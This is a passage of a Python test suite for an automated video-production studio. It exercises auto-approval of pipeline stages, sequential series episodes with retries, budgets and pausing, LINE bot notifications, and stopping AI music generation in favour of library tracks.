        for f in STAGE_FILES[stage]:
            data = GOOD if f == "captions.md" else _from0001(f).read_text(encoding="utf-8")
            if f == "proposal.json":
                d = json.loads(data); d["approval"] = {"status": "pending"}; d["selected_concept"] = "a2"; data = json.dumps(d, ensure_ascii=False)
            (tmp_path / "0002" / f).write_text(data, encoding="utf-8")
        return ClaudeResult(True, "done")

    def fake_script(args, _log) -> int:
        job = tmp_path / "0002"
        if args[0].endswith("assets.sh"):
            shutil.copytree(_from0001("assets"), job / "assets", dirs_exist_ok=True)
            shutil.copy(_from0001("asset_manifest.json"), job / "asset_manifest.json")
        elif "services.media.edit" in args:
            shutil.copy(_from0001("edit_decisions.json"), job / "edit_decisions.json")
        elif args[0].endswith("render.sh"):
            for f in ("final.mp4", "render_report.json"):
                shutil.copy(_from0001(f), job / f)
            shutil.copytree(_from0001("qa"), job / "qa", dirs_exist_ok=True)
        return 0

    store = Store(tmp_path / "studio.db")
    line = line_api.LineClient(None)
    r = Runner(store, line, "https://x.ngrok-free.app", "k", claude=fake_claude, script=fake_script)
    r.cfg = {**r.cfg, "music": {**r.cfg.get("music", {}), "default_source": "ai"}}
    r.gates = {"proposal", "assets", "compose"}                  # every gate a person would open
    return r, store, calls


@needs_0001
def test_auto_approve_runs_to_the_video_without_waiting(tmp_path: Path, monkeypatch):
    """Tạo video → Tự duyệt: góc đề xuất, nhạc theo config, contact sheet + video không chờ; ghi approved_by auto."""
    from services.orchestrator import auto_approve
    r, store, calls = _auto_runner(tmp_path, monkeypatch)
    assert "#0002" in r.handle(parse_text("video Đêm nay khi bạn ngủ, não bạn làm gì?"), "Uowner")
    auto_approve.set_mode("0002", True, "test")
    assert r.tick()
    assert store.get("0002")["state"] == "done", store.get("0002")
    assert calls == ["intake", "research", "proposal", "script", "scene_plan", "package"]
    prop = json.loads((tmp_path / "0002" / "proposal.json").read_text(encoding="utf-8"))
    assert prop["selected_concept"] == "a2" and prop["approval"]["status"] == "approved" and "tự duyệt" in prop["approval"]["by"]
    for st in ("proposal", "script", "scene_plan", "assets", "compose"):
        cp = checkpoint.read("0002", st)
        assert (cp["status"], cp["human_approved"], cp["approved_by"]) == ("completed", False, "auto"), (st, cp)   # AGENTS.md rule 4
    assert "tự duyệt" in checkpoint.read("0002", "proposal")["feedback"] and "tự duyệt" in checkpoint.read("0002", "assets")["feedback"]
    assert json.loads((tmp_path / "0002" / "assets" / "music" / "choice.json").read_text(encoding="utf-8")) == {"source": "ai", "by": "tự duyệt"}


@needs_0001
def test_turn_auto_approve_on_while_waiting_for_the_angle(tmp_path: Path, monkeypatch):
    from services.orchestrator import auto_approve
    r, store, calls = _auto_runner(tmp_path, monkeypatch)
    r.handle(parse_text("video Đêm nay khi bạn ngủ, não bạn làm gì?"), "Uowner")
    assert r.tick() and store.get("0002")["state"] == "waiting_user"        # normal job: waits for the angle
    assert checkpoint.read("0002", "proposal")["status"] == "awaiting_human"
    assert "chạy tiếp ngay" in r.set_auto("0002", True)
    assert store.get("0002")["state"] == "queued" and auto_approve.enabled("0002")
    assert r.tick() and store.get("0002")["state"] == "done"
    assert checkpoint.read("0002", "proposal")["approved_by"] == "auto"
    assert "tắt" in r.set_auto("0002", False) and not auto_approve.enabled("0002")


# ---------- series S2: episodes run one after another (docs/SERIES-PLAN.md) ----------
def _series_caption(k: int, n: int, tag: str) -> str:
    tags = f"#thuctrang #giacngu #thieungu #trinho #taptrung #suckhoe #naobo #lamviec #genz {tag}"
    lst = lambda w: "\n".join(f"{i}. {w} câu thứ {['một', 'hai', 'ba', 'bốn', 'năm'][i - 1]}" for i in range(1, 6))   # noqa: E731
    return (f"## Tiêu đề\nPhần {k}/{n}: Giấc ngủ và não\n\n## TikTok\n{lst('Caption')}\nHashtags: {tags}\n\n"
            f"## Facebook Reels\n{lst('Caption dài')}\nHashtags: {tags}\n\n## YouTube Shorts\n"
            + "\n".join(f"{i}. Ngủ và não câu {i} #Shorts" for i in range(1, 6))
            + f"\n\n## Mô tả YouTube\nVideo có dùng giọng đọc / hình ảnh do AI tạo.\nPhần trước / phần tiếp: (dán link khi đăng)\n"
            f"Hashtags: #shorts #giacngu #thieungu #trinho #taptrung #sangtao #suckhoe #naobo #genz {tag}\n\n"
            f"## 5 CTA kéo comment\n{lst('Comment cứu')}\n")


def _series_runner(tmp_path: Path, monkeypatch, fail_render_of: str | None = None, retry: int = 0, on_fail: str = "pause"):
    from services.creative import series
    from tests.creative.test_series import good_plan
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    (tmp_path / "0001").mkdir()
    calls = []

    def fake_claude(prompt: str, _timeout: int) -> ClaudeResult:
        stage = prompt.split("stage `")[1].split("`")[0]
        jid = prompt.split("Job ")[1][:4]
        calls.append((jid, stage, prompt))
        ep = json.loads((tmp_path / jid / "series_episode.json").read_text(encoding="utf-8"))
        for f in STAGE_FILES[stage]:
            data = _series_caption(ep["n"], ep["total"], ep["hashtag"]) if f == "captions.md" else _from0001(f).read_text(encoding="utf-8")
            if f == "script.json":                             # the episode's script cites the episode's facts
                mine = [x["id"] for x in json.loads((tmp_path / jid / "research_brief.json").read_text(encoding="utf-8"))["facts"]]
                d = json.loads(data)
                for sec in d["sections"]:
                    sec["sources"] = mine[:1] if sec.get("sources") else []
                data = json.dumps(d, ensure_ascii=False)
            if f == "proposal.json":
                d = json.loads(data); d["approval"] = {"status": "pending"}; d["selected_concept"] = "a2"; data = json.dumps(d, ensure_ascii=False)
            (tmp_path / jid / f).write_text(data, encoding="utf-8")
        return ClaudeResult(True, "done")

    def fake_script(args, _log) -> int:
        jid = next(a for a in args if re.fullmatch(r"\d{4}", str(a)))
        job = tmp_path / jid
        if args[0].endswith("assets.sh"):
            shutil.copytree(_from0001("assets"), job / "assets", dirs_exist_ok=True)
            shutil.copy(_from0001("asset_manifest.json"), job / "asset_manifest.json")
        elif "services.media.edit" in args:
            shutil.copy(_from0001("edit_decisions.json"), job / "edit_decisions.json")
        elif args[0].endswith("render.sh"):
            if jid == fail_render_of:
                return 1
            for f in ("final.mp4", "render_report.json"):
                shutil.copy(_from0001(f), job / f)
            shutil.copytree(_from0001("qa"), job / "qa", dirs_exist_ok=True)
        return 0

    store = Store(tmp_path / "studio.db")
    r = Runner(store, line_api.LineClient(None), "https://x.ngrok-free.app", "k", claude=fake_claude, script=fake_script)
    r.cfg = {**r.cfg, "music": {**r.cfg.get("music", {}), "default_source": "ai"}}
    r.owner = "Uowner"                                         # services/edge/app.py sets LINE_OWNER_USER_ID
    s = series.create("Giấc ngủ và bộ não", series.check_settings({"episodes": 3, "voice": "Mai Anh", "auto_retry": retry, "on_fail": on_fail}))
    plan = good_plan(3)
    claims = " · ".join(f["claim_vi"] for f in json.loads(_from0001("research_brief.json").read_text(encoding="utf-8"))["facts"])
    for f in plan["research"]["facts"]:                     # job 0001's script says these numbers: every fact carries them
        f["claim_vi"] = f"{f['claim_vi']}: {claims}"
    series.apply(s["id"], plan, approve=True, by="test")
    return r, store, calls, s["id"]


@needs_0001
def test_series_runs_episodes_in_order_with_context(tmp_path: Path, monkeypatch):
    from services.creative import series
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch)
    for _ in range(4):
        r.tick()
    data = series.load(sid)
    assert data["state"] == "done", data
    jobs = [e["job"] for e in data["episodes"]]
    assert jobs == ["0002", "0003", "0004"] and all(e["status"] == "done" for e in data["episodes"])
    assert [j for j, st, _ in calls if st == "intake"] == jobs                         # one after another
    assert not any(st == "research" for _, st, _ in calls)                            # research comes from the series pool
    rb = json.loads((tmp_path / "0003" / "research_brief.json").read_text(encoding="utf-8"))
    assert [f["id"] for f in rb["facts"]] == ["f04", "f05", "f06"] and rb["angles"][0]["title"] == data["episodes"][1]["title"]
    assert checkpoint.read("0003", "research")["notes"].startswith(f"từ research chung của series {sid}")
    assert json.loads((tmp_path / "0003" / "proposal.json").read_text(encoding="utf-8"))["selected_concept"] == "a1"   # plan's angle
    assert json.loads((tmp_path / "0003" / "voice.json").read_text(encoding="utf-8"))["voice"] == "Mai Anh"
    ep2 = json.loads((tmp_path / "0003" / "series_episode.json").read_text(encoding="utf-8"))
    assert (ep2["n"], ep2["total"], ep2["prev"]["job"], ep2["next"]["question"]) == (2, 3, "0002", data["episodes"][2]["question"])
    script_prompt = next(p for j, st, p in calls if j == "0003" and st == "script")
    assert "PHẦN 2/3" in script_prompt and data["episodes"][2]["question"] in script_prompt and "Tập trước" in script_prompt
    last = next(p for j, st, p in calls if j == "0004" and st == "script")
    assert "TẬP CUỐI" in last
    assert "Phần 3/3" in next(p for j, st, p in calls if j == "0004" and st == "package")
    intake4 = next(p for j, st, p in calls if j == "0004" and st == "intake")
    assert "Follow để xem trọn bộ series" in intake4 and data["episodes"][2]["title"] in intake4      # brief kept by the model
    # S3: job ↔ series links, list filter in order, captions of the whole series, LINE summary
    from services.bff import api
    assert api.series_link("0003") == {"id": sid, "n": 2, "total": 3, "title": data["title"], "prev_job": "0002", "next_job": "0004", "warnings": [],
                                       "state": series.load(sid)["state"]}   # state: the job page's pause / resume series buttons
    assert api.series_link("0001") is None
    lst = api.list_jobs(store, series=sid)
    assert [c["id"] for c in lst["items"]] == ["0002", "0003", "0004"] and lst["items"][0]["series"]["n"] == 1
    cap = api.series_captions(sid)
    assert cap["episodes"] == 3 and cap["text"].index("Phần 1/3 · #0002") < cap["text"].index("Phần 3/3 · #0004")
    sent = json.dumps(r.line.sent, ensure_ascii=False)
    assert f"Series {sid}" in sent and "xong: 3/3 tập" in sent and "token" in sent


@needs_0001
def test_series_pauses_on_a_failed_episode_and_skip_goes_on(tmp_path: Path, monkeypatch):
    from services.orchestrator import series_run
    from services.creative import series
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch, fail_render_of="0003")
    for _ in range(4):
        r.tick()
    data = series.load(sid)
    assert data["state"] == "paused" and [e["status"] for e in data["episodes"]] == ["done", "failed", "planned"]
    assert "Tập 2 (#0003)" in data["plan_issues"][0] and not (tmp_path / "0004").exists()   # episode 3 not made
    with pytest.raises(ValueError, match="còn lỗi"):
        series_run.act(sid, "resume")
    assert data["paused_reason"] == "episode_failed"
    series_run.act(sid, "skip")
    for _ in range(3):
        r.tick()
    data = series.load(sid)
    assert data["state"] == "done" and [e["status"] for e in data["episodes"]] == ["done", "skipped", "done"]
    with pytest.raises(ValueError):
        series_run.act(sid, "pause")                                                   # done: nothing to pause


@needs_0001
def test_series_goes_on_by_itself_when_the_failed_episode_is_fixed(tmp_path: Path, monkeypatch):
    """Tập 2 render lỗi → series dừng; sửa xong, bấm "Chạy tiếp" job đó → render lại → xong → series tự chạy tập 3."""
    from services.creative import series
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch, fail_render_of="0003")
    for _ in range(3):
        r.tick()
    assert series.load(sid)["state"] == "paused" and store.get("0003")["state"] == "failed"
    r.script = _fixed_script(r.script, tmp_path)                              # the bug is fixed (e.g. pauses shrink)
    r.handle(parse_text("resume #0003"), "ui")
    r._series_tick()                                                    # job queued again → the series is no longer "paused"
    assert series.load(sid)["state"] == "running" and series.load(sid)["episodes"][1]["status"] == "running"
    for _ in range(4):
        r.tick()
    data = series.load(sid)
    assert [e["status"] for e in data["episodes"]] == ["done", "done", "done"] and data["state"] == "done"


def _fixed_script(old, tmp_path):
    def fixed(args, log):
        if args[0].endswith("render.sh"):
            jid = next(a for a in args if re.fullmatch(r"\d{4}", str(a)))
            for f in ("final.mp4", "render_report.json"):
                shutil.copy(_from0001(f), tmp_path / jid / f)
            shutil.copytree(_from0001("qa"), tmp_path / jid / "qa", dirs_exist_ok=True)
            return 0
        return old(args, log)
    return fixed


def test_push_of_a_ui_job_goes_to_the_owner(tmp_path: Path, monkeypatch):
    """Jobs made on the web UI / by a series have user_id "ui": LINE needs a real id (400 'to' invalid) → the owner."""
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    line = line_api.LineClient(None)
    sent = []
    monkeypatch.setattr(line, "push", lambda to, msgs: sent.append(to) or True)
    r = Runner(store, line, "https://x", "k", claude=lambda p, t: ClaudeResult(False, "x"), script=lambda a, l: 0)
    store.add("0005", "ui")
    r._push(store.get("0005"), line_api.text("xin chào"))
    assert sent == []                                                     # no owner configured: nothing sent, no error
    r.owner = "Uowner123"
    r._push(store.get("0005"), line_api.text("xin chào"))
    store.add("0006", "Ureal")
    r._push(store.get("0006"), line_api.text("xin chào"))
    assert sent == ["Uowner123", "Ureal"]



@needs_0001
def test_series_budget_pauses_before_the_next_episode(tmp_path: Path, monkeypatch):
    from services.orchestrator import series_run
    from services.creative import series, usage
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch)
    d = series.load(sid)
    d["settings"]["max_tokens"] = 5000
    series.save(d)
    usage.record(f"_series/{sid}", "series_plan", "local", "m", {"total_tokens": 6000})   # the planning used it all
    r.tick()
    d = series.load(sid)
    assert d["state"] == "paused" and d["paused_reason"] == "budget" and not (tmp_path / "0002").exists()
    assert "ngân sách" in json.dumps(r.line.sent, ensure_ascii=False)
    series_run.set_budget(sid, None)
    series_run.act(sid, "resume")
    for _ in range(4):
        r.tick()
    assert series.load(sid)["state"] == "done"


def test_line_series_command_plans_and_asks_for_approval(tmp_path: Path, monkeypatch):
    from services.creative import series
    from tests.creative.test_series import good_plan
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(False, "x"), script=lambda a, l: 0)
    submitted = []
    r.tasks = type("T", (), {"submit": lambda self, kind, params: submitted.append((kind, params)) or {"id": 1}})()
    reply = r.handle(parse_text("series Quản lý tiền cho Gen Z | 3"), "Uline")
    assert "Đã tạo series S01" in reply and submitted == [("series_plan", {"series": "S01"})]
    d = series.load("S01")
    assert (d["origin"], d["line_user"], d["settings"]["episodes"], d["settings"]["auto_approve"]) == ("line", "Uline", 3, True)
    series.apply("S01", good_plan(3))                                     # as the planning task would → review
    r.tick()
    sent = json.dumps(r.line.sent, ensure_ascii=False)
    assert "Duyệt & chạy" in sent and "action=series&series=S01&do=approve" in sent
    n = len(r.line.sent)
    r.tick()
    assert len(r.line.sent) == n                                            # sent once
    assert "Đã duyệt kế hoạch series S01" in r.handle(parse_postback("action=series&series=S01&do=approve"), "Uline")
    assert series.load("S01")["state"] == "approved" and series.load("S01")["approved_by"] == "chủ studio (LINE)"
    assert "S01" in r.handle(parse_text("series"), "Uline")
    assert "✘" in r.handle(parse_postback("action=series&series=S09&do=approve"), "Uline")


def test_fit_script_asks_again_when_a_rewrite_is_too_long(tmp_path: Path, monkeypatch):
    """job 0011 (gemini-3.1-flash-lite): every rewrite came back 37–39 syllables for a 29–35 target → all dropped,
    script stayed too short. An overshoot now gets one more try with the count it wrote."""
    import services.creative.local_agent as la
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    j = tmp_path / "0002"
    j.mkdir()
    (j / "brief.json").write_text(json.dumps({"topic": "Tiền", "audience": "Gen Z", "duration_s": 60}), encoding="utf-8")
    short = "Một hai ba bốn năm sáu bảy tám chín mười."
    secs = [{"id": "hook", "kind": "hook", "narration": short}] + [{"id": f"s{i}", "kind": "value", "narration": short} for i in range(2, 9)]
    (j / "script.json").write_text(json.dumps({"title": "t", "duration_s": 60, "sections": secs}, ensure_ascii=False), encoding="utf-8")
    prompts = []

    def model(prompt, _t):
        prompts.append(prompt)
        n = 39 if "QUÁ DÀI" not in prompt else 32
        return True, "NARRATION: " + " ".join(["tiền"] * n) + "\nSUBTITLE: " + " ".join(["tiền"] * n)
    la.fit_script("0002", model, 60, rounds=1)
    sc = json.loads((j / "script.json").read_text(encoding="utf-8"))
    again = [p for p in prompts if "QUÁ DÀI" in p]
    assert again and "có 39 từ" in again[0]
    assert any(la.count_syllables(x["narration"]) == 32 for x in sc["sections"])        # the second try was taken


@needs_0001
def test_series_runs_a_failed_episode_again_by_itself(tmp_path: Path, monkeypatch):
    """Tự duyệt + tự chạy lại: tập 2 lỗi render → runner tự "Chạy tiếp" job đó (sau RETRY_DELAY_S), tối đa auto_retry lần;
    lỗi thoáng qua thì series không dừng lần nào."""
    from services.orchestrator import series_run
    from services.creative import series
    monkeypatch.setattr(series_run, "RETRY_DELAY_S", 0)
    fails = {"0003": 1}                                                    # the first render of episode 2 fails, then works
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch, retry=2)
    base = r.script

    def flaky(args, log):
        jid = next((a for a in args if re.fullmatch(r"\d{4}", str(a))), None)
        if args[0].endswith("render.sh") and fails.get(jid):
            fails[jid] -= 1
            return 1
        return base(args, log)
    r.script = flaky
    states = []
    for _ in range(6):
        r.tick()
        states.append(series.load(sid)["state"])
    data = series.load(sid)
    assert data["state"] == "done" and "paused" not in states and data["episodes"][1]["retries"] == 1
    assert "tự chạy lại lần 1/2" in json.dumps(r.line.sent, ensure_ascii=False)


@needs_0001
def test_series_still_failing_after_retries_pauses_or_skips(tmp_path: Path, monkeypatch):
    from services.orchestrator import series_run
    from services.creative import series
    monkeypatch.setattr(series_run, "RETRY_DELAY_S", 0)
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch, fail_render_of="0003", retry=1)
    for _ in range(5):
        r.tick()
    d = series.load(sid)
    assert d["state"] == "paused" and d["episodes"][1]["retries"] == 1 and "đã tự chạy lại 1 lần" in d["plan_issues"][0]
    (tmp_path / "b").mkdir()
    r2, store2, _, sid2 = _series_runner(tmp_path / "b", monkeypatch, fail_render_of="0003", retry=1, on_fail="skip")
    for _ in range(6):
        r2.tick()
    d2 = series.load(sid2)
    assert d2["state"] == "done" and [e["status"] for e in d2["episodes"]] == ["done", "skipped", "done"]
    assert "→ bỏ qua, chạy tập sau" in json.dumps(r2.line.sent, ensure_ascii=False)


@needs_0001
def test_series_paused_by_a_failure_retries_when_retries_are_allowed(tmp_path: Path, monkeypatch):
    """A series paused before auto_retry existed (S02, 2026-11-23) / with retry 0: raising the limit runs the job again."""
    from services.orchestrator import series_run
    from services.creative import series
    monkeypatch.setattr(series_run, "RETRY_DELAY_S", 0)
    fails = {"0003": 1}
    r, store, calls, sid = _series_runner(tmp_path, monkeypatch, retry=0)
    base = r.script

    def flaky(args, log):
        jid = next((a for a in args if re.fullmatch(r"\d{4}", str(a))), None)
        if args[0].endswith("render.sh") and fails.get(jid):
            fails[jid] -= 1
            return 1
        return base(args, log)
    r.script = flaky
    for _ in range(3):
        r.tick()
    assert series.load(sid)["state"] == "paused"
    series_run.set_retry(sid, 2, "pause")
    for _ in range(5):
        r.tick()
    d = series.load(sid)
    assert d["state"] == "done" and d["episodes"][1]["retries"] == 1



# ---------- review r2 minor fixes: releases from the runner, approvals kept, series setup / skip / deleted job ----------
@needs_0001
def test_music_change_is_a_draft_and_keep_old_music_restores_the_release(tmp_path: Path, monkeypatch):
    from services.orchestrator import releases
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    _copy0001(tmp_path / "0002")
    for st in jobcli.stage_names():
        auto = st in ("script", "scene_plan", "compose")              # compose passed on QA (not in line.gates)
        checkpoint.write("0002", st, "completed", gated=st in ("proposal", "script", "scene_plan", "assets", "compose"),
                         human_approved=not auto and st in ("proposal", "assets"), approved_by="auto" if auto else None)
    releases.ensure_release("0002")
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1"); store.update("0002", state="done")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    r.handle(parse_text("nhạc #0002"), "U1")                          # finished video → reopened for a music change
    assert releases.info("0002")["draft"]["by"] == Runner.MUSIC_DRAFT_BY  # v1 is kept as the release
    assert "giữ nhạc cũ" in r.handle(parse_text("giữ nhạc cũ #0002"), "U1")
    rel = releases.info("0002")
    assert rel["draft"] is None and rel["current"] == 1 and store.get("0002")["state"] == "done"
    cp = checkpoint.read("0002", "compose")
    assert (cp["status"], cp["approved_by"], cp["human_approved"]) == ("completed", "auto", False)   # not turned "human"


def _running_series(tmp_path: Path, monkeypatch):
    from services.creative import series
    from tests.creative.test_series import good_plan
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    s = series.create("Giấc ngủ", series.check_settings({"episodes": 3, "voice": "Trúc Ly"}))
    series.apply(s["id"], good_plan(), approve=True)
    series.set_state(s["id"], "running")
    store = Store(tmp_path / "studio.db")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(False, "x"), script=lambda a, l: 0)
    return r, store, s["id"]


def test_series_episode_setup_failure_cancels_the_half_made_job(tmp_path: Path, monkeypatch):
    from services.orchestrator import series_run
    from services.creative import series
    r, store, sid = _running_series(tmp_path, monkeypatch)

    def broken(*a, **k):
        raise OSError("không đọc được giọng")

    from services.media import voice_choice              # series_run reaches it through ports.media() (ADR-0018)
    monkeypatch.setattr(voice_choice, "choose", broken)
    assert series_run.start_next(r, sid) is None
    data = series.load(sid)
    assert (data["state"], data["paused_reason"]) == ("paused", "setup_failed") and "không đọc được giọng" in data["plan_issues"][0]
    assert data["episodes"][0]["status"] == "planned" and data["episodes"][0]["job"] is None
    assert store.get("0001")["state"] == "cancelled"                    # never runs as a job outside the series
    assert not (tmp_path / "_series" / sid / ".series.json.tmp").exists()  # atomic write left nothing behind


def test_series_skip_cancels_the_running_episode_and_a_deleted_job_pauses_it(tmp_path: Path, monkeypatch):
    from services.orchestrator import series_run
    from services.creative import series
    r, store, sid = _running_series(tmp_path, monkeypatch)
    jid = series_run.start_next(r, sid)
    assert jid == "0001" and store.get(jid)["state"] == "queued"          # set up → runnable (was paused meanwhile)
    with pytest.raises(ValueError, match="huỷ job đó trước"):
        series_run.act(sid, "skip")                                       # without a runner it cannot cancel the job
    series_run.act(sid, "skip", r)
    assert store.get(jid)["state"] == "cancelled" and series.load(sid)["episodes"][0]["status"] == "skipped"
    jid2 = series_run.start_next(r, sid)
    store.delete(jid2)                                                    # deleted on the web UI
    series_run.tick(r)
    data = series.load(sid)
    assert data["state"] == "paused" and "đã bị xoá" in data["plan_issues"][0]


def test_uncounted_model_calls_still_use_the_series_budget(tmp_path: Path, monkeypatch):
    from services.creative import series
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    counted = {"calls": 2, "tokens": 20000, "no_count": 0}
    uncounted = {"calls": 3, "tokens": 0, "no_count": 3}                  # provider gave no token count
    assert series.tokens_used("S09", {"0001": counted, "0002": uncounted}) == 20000 + 3 * 10000
    assert series.tokens_used("S09", {"0002": uncounted}) == 3 * series.UNCOUNTED_CALL_TOKENS


@pytest.mark.skipif(not shutil.which("ffmpeg"), reason="needs ffmpeg")
def test_series_library_music_picks_a_track_at_the_music_step(tmp_path: Path, monkeypatch):
    """Series music "library": the episode job gets a library track (cut for its own length), not AI music."""
    from services.orchestrator import series_run
    from services.creative import series
    r, store, sid = _running_series(tmp_path, monkeypatch)
    _tone(tmp_path / "music" / "chill.mp3", 0, 90)
    series_run.set_music(sid, "library")
    jid = series_run.start_next(r, sid)
    mdir = tmp_path / jid / "assets" / "music"
    assert json.loads((mdir / "choice.json").read_text())["auto_pick"] is True
    assert "thư viện" in r._music_label(jid)
    (tmp_path / jid / "script.json").write_text(json.dumps({"duration_s": 57.0}), encoding="utf-8")
    ran = []
    r.script = lambda a, l: ran.append(a) or 1                            # stop after the first script
    r._assets(store.get(jid))
    choice = json.loads((mdir / "choice.json").read_text())
    assert choice["source"] == "file" and choice["name"].startswith("chill") and not choice.get("auto_pick")
    assert "services.media.music_cut" in ran[0]                              # the library track is cut, no ACE-Step
    assert series.load(sid)["settings"]["music"] == "library"


def test_ai_music_tree_of_one_job():
    """Web UI “Dừng nhạc AI”: only THIS job's services.media.music → uv → ACE-Step, children listed after the top."""
    from services.orchestrator import orphans
    acestep = "/x/AI-film-studio/models/ACE-Step-1.5/.venv/bin/python3 cli.py -c /x/projects/{j}/assets/music/acestep.toml"
    rows = [{"pid": 10, "ppid": 1, "pgid": 10, "etime": "1", "command": "bash ./scripts/assets.sh 0017 --music ai"},
            {"pid": 11, "ppid": 10, "pgid": 10, "etime": "1", "command": "uv run python -m services.media.music 0017"},
            {"pid": 12, "ppid": 11, "pgid": 10, "etime": "1", "command": "/v/bin/python3 -m services.media.music 0017"},
            {"pid": 13, "ppid": 12, "pgid": 10, "etime": "1", "command": "/home/u/.local/bin/uv run python cli.py -c /x/projects/0017/assets/music/acestep.toml"},
            {"pid": 14, "ppid": 13, "pgid": 10, "etime": "1", "command": acestep.format(j="0017")},
            {"pid": 20, "ppid": 1, "pgid": 20, "etime": "1", "command": "uv run python -m services.media.music 0016"},
            {"pid": 30, "ppid": 1, "pgid": 30, "etime": "1", "command": acestep.format(j="0018")}]
    assert orphans.music_trees("0017", rows) == [[11, 12, 13, 14]]          # not assets.sh itself, not 0016 / 0018
    assert orphans.music_trees("0018", rows) == [[30]] and orphans.music_trees("0099", rows) == []


@needs_0001
def test_switch_ai_music_to_library_while_assets_run(tmp_path: Path, monkeypatch):
    """Job 0017: ACE-Step ran 18 min on a 6 GB card. “Dừng nhạc AI → nhạc thư viện”: the music process stops, the
    assets.sh run ends, then ONLY the music is made again from the library — voice + pictures stay."""
    from services.notify.commands import Command
    from services.orchestrator import orphans
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_MUSIC_DIR", str(tmp_path / "music"))
    (tmp_path / "music").mkdir()
    (tmp_path / "music" / "cute.mp3").write_bytes(b"x")
    job = tmp_path / "0002"
    mdir = job / "assets" / "music"
    mdir.mkdir(parents=True)
    (mdir / "choice.json").write_text(json.dumps({"source": "ai", "by": "tự duyệt"}), encoding="utf-8")
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    stopped = []
    monkeypatch.setattr(orphans, "stop_music", lambda j: stopped.append(j) or [11, 12])
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    switch = Command("music_switch", job="0002", args={"track": "cute.mp3"})
    assert "không đang tạo nhạc" in r.handle(switch, "U1") and not stopped              # only while the step runs
    store.update("0002", state="running", stage="assets")
    assert r.handle(Command("music_switch", job="0002", args={"track": "nope.mp3"}), "U1").startswith("✘")
    ran, replies = [], []

    def script(args, _log):
        ran.append(args)
        if args[0].endswith("assets.sh") and "ai" in args:                 # the person presses the button meanwhile
            replies.append(r.handle(switch, "U1"))
            return 1                                                        # music step stopped → assets.sh exit 1
        if args[0].endswith("assets.sh"):
            m = json.loads(_from0001("asset_manifest.json").read_text(encoding="utf-8"))
            (job / "asset_manifest.json").write_text(json.dumps({**m, "job_id": "0002"}), encoding="utf-8")
        return 0
    r.script = script
    monkeypatch.setattr(r, "_auto_cut", lambda j, ch: {**ch, "from_s": 0.0, "length_s": 60.0, "auto_cut": False})
    r._assets(store.get("0002"))
    assert "Đã dừng nhạc AI của job #0002" in replies[0] and stopped == ["0002"]
    assert ran[0][:4] == ["./scripts/assets.sh", "0002", "--music", "ai"]
    assert "services.media.music_cut" in ran[1] and str(tmp_path / "music" / "cute.mp3") in ran[1]
    assert ran[2][:4] == ["./scripts/assets.sh", "0002", "--music", "file"] and "--only" in ran[2] and "music" in ran[2]
    assert not (mdir / "switch.json").exists() and store.get("0002")["state"] != "failed"


def test_switch_ai_music_of_a_job_left_by_a_stopped_gateway(tmp_path: Path, monkeypatch):
    """./run.sh again while ACE-Step ran → the job waits (paused, orphan_process); the button stops that old tree and
    queues only the music again."""
    from services.notify.commands import Command
    from services.orchestrator import orphans
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("STUDIO_MUSIC_DIR", str(tmp_path / "music"))
    (tmp_path / "music").mkdir()
    (tmp_path / "music" / "cute.mp3").write_bytes(b"x")
    (tmp_path / "0002" / "assets" / "music").mkdir(parents=True)
    store = Store(tmp_path / "studio.db")
    store.add("0002", "U1")
    store.update("0002", state="paused", stage="assets", reason="orphan_process")
    monkeypatch.setattr(orphans, "stop_music", lambda j: [14])
    monkeypatch.setattr(orphans, "scan", lambda *a: [{"pid": 10, "job": "0002"}, {"pid": 20, "job": "0003"}])
    killed = []
    monkeypatch.setattr(orphans, "stop", lambda pid: killed.append(pid) or {"pids": [pid]})
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
    reply = r.handle(Command("music_switch", job="0002", args={"track": ""}), "U1")
    assert "Đã dừng nhạc AI" in reply and killed == [10]
    row = store.get("0002")
    assert (row["state"], row["reason"]) == ("queued", "music_redo") and not (tmp_path / "0002" / "assets" / "music" / "switch.json").exists()


def test_scan_says_when_ps_could_not_run(monkeypatch):
    from services.orchestrator import orphans
    monkeypatch.setattr(orphans, "_ps", lambda: None)
    assert orphans.scan() == [] and not orphans.last_scan_ok() and orphans.music_trees("0017") == []
    monkeypatch.setattr(orphans, "_ps", lambda: [])
    assert orphans.scan() == [] and orphans.last_scan_ok()


def test_job_paused_for_an_orphan_goes_on_when_the_orphan_is_gone(tmp_path: Path, monkeypatch):
    """Paused (orphan_process) while a process of the previous gateway runs → queued by the runner tick once it is gone;
    a job the person stopped on purpose (orphan_stopped) stays paused."""
    from services.orchestrator import orphans
    monkeypatch.setenv("STUDIO_DATA_DIR", str(tmp_path))
    store = Store(tmp_path / "studio.db")
    for jid in ("0002", "0003"):
        store.add(jid, "U1")
    store.update("0002", state="paused", stage="assets", reason="orphan_process")
    store.update("0003", state="paused", stage="assets", reason="orphan_stopped")
    r = Runner(store, line_api.LineClient(None), "https://x", "k", claude=lambda p, t: ClaudeResult(True), script=lambda a, l: 0)
